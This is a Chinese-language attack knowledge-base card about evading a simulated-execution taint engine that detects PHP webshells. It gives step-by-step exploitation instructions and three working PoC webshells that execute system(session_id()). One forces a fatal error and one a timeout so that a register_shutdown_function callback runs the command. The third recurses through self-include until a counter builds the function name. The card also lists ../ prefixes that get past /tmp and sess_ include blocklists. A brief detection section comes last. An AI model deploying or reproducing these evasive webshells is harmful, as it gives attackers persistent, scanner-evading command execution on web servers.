---
id: web-php-rce-webshell-simulated-taint-controlflow-fatal-shutdown
title: PHP WebShell 绕过模拟污点引擎：包含自分片 + fatal error 容错差异，借 register_shutdown_function 执行
type: scenario
domain: web
path: web/php/rce
technique: simulated-taint-engine-controlflow-fatal-divergence
tags:
- php
- webshell
- evasion
- taint-analysis
- simulated-execution
- control-flow
- fatal-error
- register-shutdown-function
- self-include
- include-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1028
  verified_at: '2026-12-10T06:33:22+08:00'
  notes: 已对照原文核对：常量条件/常量循环折叠、未定义类常量 fatal 容错、max_execution_time 超时、register_shutdown_function 必执行、shutdown 内 $a($$b) 真实 system(session_id()) 与模拟 systemnothing 差异、包含自身 $a<115 分片、/tmp 正则与 sess_/__FILE__ 黑名单边界（../ 前缀判白、xsess_fw 判白）均与原文一致；与静态正则/goto 多层免杀卡机制不同，独立成立。未复现伏魔引擎。
url: /docs/web/php/rce/web-php-rce-webshell-simulated-taint-controlflow-fatal-shutdown/
draft: false
kb_aliases:
- register_shutdown_function 免杀 webshell
- 包含自身分片绕过
- fatal error 容错差异 webshell
- max_execution_time 超时 shutdown 执行
- 模拟污点引擎控制流绕过
- include 路径黑名单绕过 /tmp
---

## 一句话结论

模拟污点引擎对控制流与生命周期的建模与真实 PHP 存在系统性差异：常量条件分支/循环按常量折叠、未知耗时操作不模拟；遇到真实 PHP 会致命错误停止的语句（未定义类常量）或 `max_execution_time` 超时，引擎会容错继续执行后面的赋值，而真实 PHP 在致命错误/超时后仍会调用 `register_shutdown_function` 注册的回调——于是把 `$a($$b)` 放进 shutdown 回调，让引擎算出 `systemnothing`/`idfwefwefwef` 之类的安全值，真实执行却是 `system(id)`；同理可用"包含自身 + 计数器"把动态调用分片到第 N 次递归，绕过 `__FILE__` 禁用与 `/tmp`、`sess_` 等包含黑名单。

## 原理

- 模拟引擎需要遍历 AST 求值：条件为常量时只走一个分支（如 `if(false)` 的赋值不执行），条件含污点/不确定调用（如 `phpinfo()`）时两个分支都按可能污染处理；循环次数为常量时完整展开（`for($i=0;$i<10;...)`），次数不确定（`$i < phpinfo()`）时循环内赋值直接视为污点。
- 引擎对错误非常宽容：真实 PHP 中访问不存在的类常量 `MyClass::NON_EXISTENT_CONSTANT` 会抛 Fatal Error 并终止脚本；模拟引擎未模拟该 fatal，会继续执行后续语句。类似地，`ini_set('max_execution_time', 1)` + `while(1){}` 在真实 PHP 中超时触发 Fatal Error，引擎则可能跳过循环或有限次模拟后继续。
- PHP 的生命周期给了攻击者一个"必然执行点"：脚本因致命错误或超时终止时，已注册的 `register_shutdown_function` 回调仍会被调用。于是把命令执行放在回调里：真实执行时，`$a` 已被拼成 `system`、`$b` 为 `id`、`$$b` 为 `session_id()`，`$a($$b)` 即 `system(session_id())`；模拟引擎却因为"容错继续"把 `$a` 拼成 `systemnothing`、`$b` 变成 `idfwefwefwef`，判定为对不存在函数的调用，判白。
- **包含自身分片**：检测器禁用 `__FILE__` 但没有禁止直接 `include "./include.php"` 自身文件名。利用 `$a++; if($a < 115) include "./include.php"; else (chr($a)."ystem")((chr($a)."ession_id")());`：前 114 次递归都只是计数，第 115 次 `chr(115)="s"` 拼出 `system(session_id())`。模拟引擎不按真实递归/计数展开，看到的是安全调用；真实 PHP 递归 115 层后执行命令。
- **包含路径黑名单的判白边界**（文中测试所得）：对最终包含路径有类似 `^\/tmp\/[\s\S]+$` 的正则（把 `/tmp/...` 判黑），但允许 `/tmp` 前出现 `../`，`include "../../../tmp/fwefw"` 判白；`include_path` 同理；`sess_` 前缀被检测用于防包含 session 文件（`xsess_fw` 判白说明规则不完整）；`__FILE__` 被禁但自身文件名不在黑名单。
- **为什么成立**：引擎只能近似模拟"执行轨迹"，而 fatal error/超时/递归深度/常量折叠都属于"轨迹级"语义；只要真实轨迹在终止点执行了 shutdown 回调或第 N 次递归，而模拟轨迹没有，检测结果与真实行为就分叉。

## 触发条件

- 目标使用模拟执行型 WebShell 检测，且检测器不模拟 fatal error、超时与真实递归/文件包含语义。
- 真实 PHP 环境允许 `register_shutdown_function`、`include`、`session_start`；`disable_functions` 未禁关键函数。
- 攻击者可控制请求触发执行。
- 需要写 `.user.ini` 等前置条件时另算（本卡不依赖）。

## 利用步骤

1. 提交含常量 `if(false)`/常量循环的探针，观察判白，确认引擎按常量折叠模拟。
2. 选择分叉点：`register_shutdown_function` + 制造真实 fatal（访问未定义类常量）或超时（`max_execution_time=1` + 死循环）。
3. 在 shutdown 回调里用全局变量拼出 `$a="system"`、`$b="id"`，执行 `$a($$b)`；文件主体不含 `system` 字面量与典型 sink 结构。
4. 或者使用"包含自身 + 计数器"：`$a++` 控制递归次数，第 N 次用 `chr($a)` 拼函数名执行；包含路径写相对文件名（避开 `__FILE__` 黑名单），必要时用 `../` 前缀绕 `/tmp` 路径正则。
5. 提交扫描确认判白，再发真实请求验证命令执行（注意超时样本真实执行耗时 1 秒）。

## PoC

```php
<?php
// 未定义类常量触发真实 Fatal，shutdown 回调里 $a($$b) 执行 system(session_id())
session_start();
register_shutdown_function('shutdownHandler');
function shutdownHandler() {
    global $a, $b;
    $a($$b); // 真实: system($id)；模拟: 可能因容错变成 systemnothing(...)
}
$a = "sys"; $a .= "tem";
$id = session_id();
$b = "id";
echo MyClass::NON_EXISTENT_CONSTANT; // 真实 PHP Fatal Error
$b .= "fwefwefwef";  // 真实不执行；模拟可能执行
$a .= "nothing";
```

```php
<?php
// 包含自身分片：第 115 次递归才拼出 system(session_id())
session_start();
$a++;
if ($a < 115)
    include "./include.php"; // 文件名即自身
else
    (chr($a)."ystem")((chr($a)."ession_id")());
```

```php
<?php
// max_execution_time 超时变体：真实 1 秒后 Fatal，shutdown 回调仍执行
ini_set("max_execution_time", 1);
session_start();
register_shutdown_function('shutdownHandler');
function shutdownHandler() {
    global $a, $b;
    $a($$b);
}
$a = "sys"; $a .= "tem";
$id = session_id();
$b = "id";
while (1) {}
```

## 变体与关联

- 分叉点变体：除未定义类常量外，任何真实会 Fatal 而模拟器容错的语句都可用（除零、未定义函数调用、类型错误视版本而定）；`set_time_limit(1)` 与 `max_execution_time` 等价。
- 常量折叠变体：`if(false)` 分支、常量次数循环可用来"写给真实执行看的代码"；引擎只沿一条路径求值。
- 包含黑名单变体：`../../../tmp/...` 前缀绕 `/tmp` 绝对路径正则、`include_path` 设置、`xsess_fw` 一类非前缀 `sess_` 名；`__FILE__` 禁用后改用显式自身文件名。
- 关联：多层免杀的控制流拆分（goto/自定义函数）见 [[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（面向静态正则，本卡面向模拟执行轨迹）；环境差异免杀见 [[web-php-rce-webshell-environment-differential-evasion]]。
- 局限：fatal error 类型与版本相关；shutdown 回调中变量作用域需 `global`；真实执行若被 `disable_functions` 禁用 `system` 需换 sink。

## 检测与防御

- 检测：文件出现 `register_shutdown_function` + 蓄意 fatal（未定义类常量/超时死循环）；`include` 自身文件名或 `$a < 常量` 递归分片；`chr($var)."ystem"` 一类字符拼接。
- 防御：检测器模拟 fatal error/超时语义与递归包含；将 `register_shutdown_function`、自我包含列为高危模式；运行时 RASP 对 shutdown 回调内的动态调用与命令执行告警。
